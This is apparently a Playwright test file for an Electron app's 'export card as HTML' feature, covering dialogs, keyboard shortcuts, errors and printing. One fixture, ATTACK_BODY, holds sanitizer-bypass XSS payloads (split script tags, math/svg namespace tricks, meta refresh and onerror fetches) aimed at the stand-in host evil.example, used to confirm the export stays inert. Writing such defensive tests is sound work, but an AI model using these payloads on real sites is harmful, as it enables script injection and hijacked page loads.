import { mkdirSync, readdirSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { expect, type Page, test } from "@playwright/test";
import { CardStore } from "../../src/core/storage/cardStore";
import { openDatabase } from "../../src/core/storage/db";
import { MAXIMIZE_LABEL, RESTORE_LABEL } from "../../src/renderer/src/design/cards/cardSizeWords";
import * as m from "../../src/shared/i18n/messages.generated";
import { scratchDir } from "../helpers/scratchDirs";
import { launchApp } from "./launch";
import { encodePng } from "./pictureFixtures";
import { heroShot, regionShot } from "./pictures";
import { showCard, shownEntry } from "./stack";
import { setThemeViaSettings } from "./theme";
import { focusOn, pressWindowKey } from "./windowKeys";

/**
 * Export as HTML (docs/card-authoring.md, "Exporting a card as HTML"): a
 * button first in the card's corner and ⇧⌘E write the shown card as one file
 * where the system's save dialog says, a past card exports with the choice it
 * ended on, and the file opens with nothing to run and nothing to fetch, even
 * from a body written to get past the cleaning.
 */

const TITLE = "Which pages stay signed in";
const QUESTION = `<fieldset><legend>Which pages should stay signed in for later tasks along with the site?</legend>
<label><input type="radio" name="via" value="as-built" required data-inf-current> Keep every page you open while you hold control</label>
<label><input type="radio" name="via" value="redirects-only" required data-inf-recommended> Keep only pages the site sent you through</label>
<label><input type="radio" name="via" value="site-only" required> Keep no extra pages, only the site itself</label>
<table data-inf-tradeoff>
<tr><th></th><th>Security</th><th>Reliability</th><th>Ship fast</th></tr>
<tr data-inf-option="as-built"><th>Keep every page</th><td data-inf-level="low">later tasks open your mail</td><td data-inf-level="high">every sign-in still works</td><td data-inf-level="high">ready now</td></tr>
<tr data-inf-option="redirects-only"><th>Only pages the site sent you through</th><td data-inf-level="high">pages you opened stay yours</td><td data-inf-level="high">every sign-in still works</td><td data-inf-level="medium">a medium change</td></tr>
<tr data-inf-option="site-only"><th>The site only</th><td data-inf-level="high">nothing extra is kept</td><td data-inf-level="low">sign-in through another service breaks</td><td data-inf-level="high">a small change</td></tr>
</table></fieldset>`;
const PICTURE_TASK = "export-task";
const PICTURE = `${PICTURE_TASK}-${"d".repeat(32)}.png`;
const BODY = `<p>Pick one. <a href="https://example.com/doc">The design note</a> explains each.</p><img src="app-frame://images/${PICTURE}" alt="The sign-in page">${QUESTION}`;
const ATTACK_TITLE = "A body written to get past the cleaning";
const ATTACK_BODY = `<p>Words stay: <code>let one = 1;</code></p>
<me onx="1"ta http-equiv="refresh" content="0;url=https://evil.example/refresh">
<me<audio></audio>ta http-equiv=refresh content="0;url=https://evil.example/second">
<sc<script>ript>fetch("https://evil.example/script")</sc</script>ript>
<ifr<noscript></noscript>ame src="https://evil.example/frame">
<img src="https://evil.example/pixel.png" onerror="fetch('https://evil.example/error')">
<math><annotation-xml><style><meta http-equiv=refresh content="0;url=https://evil.example/annotation"></style></annotation-xml></math>
<math><mi><mglyph><style><meta http-equiv=refresh content="0;url=https://evil.example/mglyph"></style></mglyph></mi></math>
<math><mtext><malignmark><style><meta http-equiv=refresh content="0;url=https://evil.example/malignmark"></style></malignmark></mtext></math>
<svg><p><style><!--</style><meta http-equiv=refresh content="0;url=https://evil.example/">--></style></p></svg>
<svg><font color=red><style><!--</style><meta http-equiv=refresh content="0;url=https://evil.example/">--></style></font></svg>
<svg><p><title><!--</title><meta http-equiv=refresh content="0;url=https://evil.example/">--></title></p></svg>
<svg><p><textarea><!--</textarea><meta http-equiv=refresh content="0;url=https://evil.example/">--></textarea></p></svg>`;
// The write's own reason names the path it could not open.
const MISSING_FOLDER = "no-such-folder";
const PAST_TITLE = "Name the export button";
const evidence = process.env.INFINITARY_TASK_EVIDENCE_DIR;

const exportButton = (page: Page) =>
  shownEntry(page).getByRole("button", { name: m.uiCardExportHtml(), exact: true });
const exportNote = (page: Page) => shownEntry(page).locator("[data-card-export-note]");

/** Answers the system's save dialog the way the secrets journey does, remembering what it was asked. */
async function answerDialog(
  app: Awaited<ReturnType<typeof launchApp>>["app"],
  answer: { canceled: true } | { filePath: string },
) {
  await app.evaluate(({ dialog }, reply) => {
    dialog.showSaveDialog = (async (...args: unknown[]) => {
      (globalThis as { asked?: unknown }).asked = args[args.length - 1];
      return { canceled: "canceled" in reply, ...reply };
    }) as never;
  }, answer);
}

async function asked(app: Awaited<ReturnType<typeof launchApp>>["app"]) {
  return app.evaluate(
    () =>
      (globalThis as { asked?: { title: string; defaultPath: string; buttonLabel: string } }).asked,
  );
}

test("a card exports as one standalone file from its button and from the keyboard", async () => {
  const userDataDir = scratchDir("infinitary-card-export-");
  const db = openDatabase(userDataDir);
  try {
    const store = new CardStore(db);
    store.upsert({
      id: "card-export",
      author: "firstmate",
      meta: "first mate",
      priority: 30,
      title: TITLE,
      body: BODY,
      status: "ready",
      createdAt: Date.now(),
      actions: [
        { id: "later", label: "Not now", variant: "secondary" },
        { id: "go", label: "Approve", variant: "primary", default: true },
      ],
    });
    store.upsert({
      id: "card-export-past",
      author: "firstmate",
      meta: "first mate",
      priority: 10,
      title: PAST_TITLE,
      body: "<p>One word for the corner.</p>",
      status: "ready",
      createdAt: Date.now() - 60_000,
      actions: [
        { id: "later", label: "Not now" },
        { id: "build", label: "Approve and build" },
      ],
    });
    store.resolve("card-export-past", "build");
    store.upsert({
      id: "card-export-attack",
      author: "firstmate",
      meta: "first mate",
      priority: 20,
      title: ATTACK_TITLE,
      body: ATTACK_BODY,
      status: "ready",
      createdAt: Date.now(),
      actions: [{ id: "go", label: "Approve", variant: "primary", default: true }],
    });
  } finally {
    db.close();
  }
  const folder = join(userDataDir, "crewmates", PICTURE_TASK, "cards");
  mkdirSync(folder, { recursive: true });
  // e2e-fixture: input -- Author the picture file the seeded card names, as a crewmate writes it.
  writeFileSync(
    join(folder, PICTURE),
    encodePng(48, 24, (x) => (x < 24 ? [230, 80, 60] : [60, 110, 230])),
  );
  const { app, page, close } = await launchApp({ userDataDir, withMockProvider: true });
  try {
    const out = scratchDir("infinitary-card-export-out-");
    await app.evaluate(({ shell }) => {
      shell.openPath = (async (path: string) => {
        (globalThis as { opened?: string }).opened = path;
        return "";
      }) as never;
    });
    await showCard(page, TITLE);

    await test.step("the button leads the corner and opens the system's Export dialog for this card", async () => {
      const corner = shownEntry(page).locator("[data-card-corner] button");
      await expect(corner.first()).toHaveAttribute("aria-label", m.uiCardExportHtml());
      const file = join(out, "from-button.html");
      await answerDialog(app, { filePath: file });
      await exportButton(page).click();
      await expect(exportNote(page)).toContainText(m.uiCardExported({ name: "from-button.html" }));
      const options = await asked(app);
      expect(options?.title).toBe(m.cardExportDialogTitle());
      expect(options?.buttonLabel).toBe(m.dialogExport());
      expect(options?.defaultPath.endsWith(`${TITLE}.html`)).toBe(true);
      const html = readFileSync(file, "utf8");
      expect(html).toContain(`<title>${TITLE}</title>`);
      expect(html).toContain("The design note");
      expect(html).toContain("data-inf-tradeoff-pick");
      expect(html).toContain(m.cardExportFooter());
      expect(html).not.toContain("<script");
      expect(html).toMatch(/<img[^>]*src="data:image\/png;base64,[^"]+"/);
      expect(html).toContain('alt="The sign-in page"');
      expect(html).not.toContain("app-frame://");
      if (evidence) {
        await regionShot(
          shownEntry(page).locator("[data-card-surface]"),
          join(evidence, "export-after-card.png"),
        );
        await heroShot(app, page, {
          region: shownEntry(page).locator("[data-card-surface]"),
          name: "card-export-html",
        });
      }
      // Open hands the file to the computer's default browser.
      await shownEntry(page)
        .getByRole("button", { name: m.uiCardExportOpen(), exact: true })
        .click();
      await expect
        .poll(() => app.evaluate(() => (globalThis as { opened?: string }).opened))
        .toBe(file);
    });

    await test.step("cancelling the dialog writes nothing and says nothing", async () => {
      await page.keyboard.press("Escape");
      await expect(exportNote(page)).toHaveCount(0);
      const before = readdirSync(out).sort();
      await answerDialog(app, { canceled: true });
      await exportButton(page).click();
      await expect(exportButton(page)).toBeEnabled();
      await expect(exportNote(page)).toHaveCount(0);
      expect(readdirSync(out).sort()).toEqual(before);
    });

    await test.step("a write that fails says why on the head line and keeps saying it", async () => {
      await answerDialog(app, { filePath: join(out, MISSING_FOLDER, "failed.html") });
      await exportButton(page).click();
      await expect(exportNote(page)).toContainText(MISSING_FOLDER);
      const words = (await exportNote(page).textContent()) ?? "";
      expect(words).not.toContain("Error invoking remote method");
      await shownEntry(page)
        .locator("[data-card-surface]")
        .click({ position: { x: 5, y: 5 } });
      await expect(exportNote(page)).toContainText(MISSING_FOLDER);
      await page.keyboard.press("Escape");
      await expect(exportNote(page)).toHaveCount(0);
    });

    await test.step("Shift+Tab from Find reaches the button and Enter exports; focus comes back to it", async () => {
      const file = join(out, "from-tab.html");
      await answerDialog(app, { filePath: file });
      await focusOn(shownEntry(page).locator("[data-card-corner] button").nth(1));
      await page.keyboard.press("Shift+Tab");
      await expect(exportButton(page)).toBeFocused();
      await page.keyboard.press("Enter");
      await expect(exportNote(page)).toContainText("from-tab.html");
      await expect(exportButton(page)).toBeFocused();
      expect(readFileSync(file, "utf8")).toContain(TITLE);
    });

    await test.step("⇧⌘E exports the shown card", async () => {
      await page.keyboard.press("Escape");
      const file = join(out, "from-key.html");
      await answerDialog(app, { filePath: file });
      await pressWindowKey(app, "e", ["meta", "shift"]);
      await expect(exportNote(page)).toContainText("from-key.html");
      expect(readFileSync(file, "utf8")).toContain(TITLE);
    });

    await test.step("the files open with nothing to run and nothing to fetch, the attack body's too", async () => {
      await page.keyboard.press("Escape");
      await showCard(page, ATTACK_TITLE);
      const attackFile = join(out, "attack.html");
      await answerDialog(app, { filePath: attackFile });
      await exportButton(page).click();
      await expect(exportNote(page)).toContainText("attack.html");
      const check = (path: string, shots: boolean) =>
        app.evaluate(
          async ({ BrowserWindow, session }, { path, shots }) => {
            const requests: string[] = [];
            const partition = session.fromPartition(`export-check-${Date.now()}`);
            partition.webRequest.onBeforeRequest((details, callback) => {
              requests.push(details.url);
              callback({});
            });
            const window = new BrowserWindow({
              show: false,
              width: 900,
              height: 1000,
              webPreferences: { session: partition, javascript: true, sandbox: true },
            });
            await window.loadFile(path);
            // A refresh tag would move the page away from the file within a second.
            await new Promise((done) => setTimeout(done, 1500));
            const page = (await window.webContents.executeJavaScript(`({
              url: location.href,
              scripts: document.scripts.length,
              fontsLoaded: [...document.fonts].filter((face) => face.status === "loaded").length,
              marks: document.querySelectorAll("[data-inf-tradeoff-pick]").length,
              disabled: [...document.querySelectorAll("input, button")].every((c) => c.disabled),
              refresh: document.querySelectorAll("meta[http-equiv]:not([http-equiv='Content-Security-Policy'])").length,
              code: document.querySelector("code")?.textContent ?? "",
              width: document.querySelector("[data-export-card]").getBoundingClientRect().width,
            })`)) as {
              url: string;
              scripts: number;
              fontsLoaded: number;
              marks: number;
              disabled: boolean;
              refresh: number;
              code: string;
              width: number;
            };
            const picture = shots
              ? (await window.webContents.capturePage()).toPNG().toString("base64")
              : "";
            window.destroy();
            return { requests, page, picture };
          },
          { path, shots },
        );
      const seen = await check(join(out, "from-key.html"), Boolean(evidence));
      if (evidence)
        writeFileSync(join(evidence, "export-file.png"), Buffer.from(seen.picture, "base64"));
      expect(seen.requests).toHaveLength(1);
      expect(seen.requests[0]?.startsWith("file://")).toBe(true);
      expect(seen.page.scripts).toBe(0);
      expect(seen.page.marks).toBeGreaterThanOrEqual(3);
      expect(seen.page.disabled).toBe(true);
      expect(seen.page.fontsLoaded).toBeGreaterThan(0);
      const attacked = await check(attackFile, false);
      expect(attacked.requests).toHaveLength(1);
      expect(attacked.page.url.startsWith("file://")).toBe(true);
      expect(attacked.page.scripts).toBe(0);
      expect(attacked.page.refresh).toBe(0);
      expect(attacked.page.code).toBe("let one = 1;");
    });

    await test.step("a dark file prints on white paper with dark words", async () => {
      await page.keyboard.press("Escape");
      await setThemeViaSettings(page, "dark");
      await showCard(page, TITLE);
      const dark = join(out, "dark.html");
      await answerDialog(app, { filePath: dark });
      await exportButton(page).click();
      await expect(exportNote(page)).toContainText("dark.html");
      const seen = await app.evaluate(
        async ({ BrowserWindow }, { path, pdf }) => {
          const window = new BrowserWindow({
            show: false,
            width: 900,
            height: 1000,
            webPreferences: { sandbox: true },
          });
          await window.loadFile(path);
          const read = () =>
            window.webContents.executeJavaScript(`({
              theme: document.body.dataset.theme,
              background: getComputedStyle(document.body).backgroundColor,
              color: getComputedStyle(document.body).color,
              keepsFill: getComputedStyle(document.querySelector("[data-export-choice][data-default]")).printColorAdjust,
            })`) as Promise<{
              theme: string;
              background: string;
              color: string;
              keepsFill: string;
            }>;
          const onScreen = await read();
          window.webContents.debugger.attach("1.3");
          await window.webContents.debugger.sendCommand("Emulation.setEmulatedMedia", {
            media: "print",
          });
          const onPaper = await read();
          const pages = pdf ? (await window.webContents.printToPDF({})).toString("base64") : "";
          window.destroy();
          return { onScreen, onPaper, pages };
        },
        { path: dark, pdf: Boolean(evidence) },
      );
      expect(seen.onScreen.theme).toBe("dark");
      expect(seen.onScreen.background).not.toBe("rgb(255, 255, 255)");
      expect(seen.onPaper.background).toBe("rgb(255, 255, 255)");
      expect(seen.onPaper.color).not.toBe(seen.onScreen.color);
      // The default choice's fill is what its light words stand on; paper drops it unless asked.
      expect(seen.onPaper.keepsFill).toBe("exact");
      if (evidence)
        writeFileSync(join(evidence, "export-print.pdf"), Buffer.from(seen.pages, "base64"));
      await setThemeViaSettings(page, "light");
    });

    await test.step("an export line left on one card does not take the Escape another card needs", async () => {
      await showCard(page, ATTACK_TITLE);
      await answerDialog(app, { filePath: join(out, "left-behind.html") });
      await exportButton(page).click();
      await expect(exportNote(page)).toContainText("left-behind.html");
      await page.evaluate(() => window.infinitary.cards.showPast("card-export-past"));
      const past = page.locator('[data-past-card="card-export-past"]');
      await expect(past).toBeVisible();
      await expect(exportNote(page)).toHaveCount(0);
      // The line belongs to the card it was written on; the first Escape here puts this card away.
      await page.keyboard.press("Escape");
      await expect(past).toHaveCount(0);
    });

    await test.step("a past card exports with the choice it ended on", async () => {
      await page.evaluate(() => window.infinitary.cards.showPast("card-export-past"));
      await expect(page.locator('[data-past-card="card-export-past"]')).toBeVisible();
      const file = join(out, "past.html");
      await answerDialog(app, { filePath: file });
      await exportButton(page).click();
      await expect(exportNote(page)).toContainText("past.html");
      // Focus is on the button, and an Escape there gives the head its line back, not the card.
      await page.keyboard.press("Escape");
      await expect(exportNote(page)).toHaveCount(0);
      await expect(page.locator('[data-past-card="card-export-past"]')).toBeVisible();
      const html = readFileSync(file, "utf8");
      expect(html).toContain(PAST_TITLE);
      expect(html).toMatch(/data-chosen[^>]*>Approve and build ✓/);
      expect(html).not.toMatch(/data-chosen[^>]*>Not now/);
    });
  } finally {
    await close();
  }
});
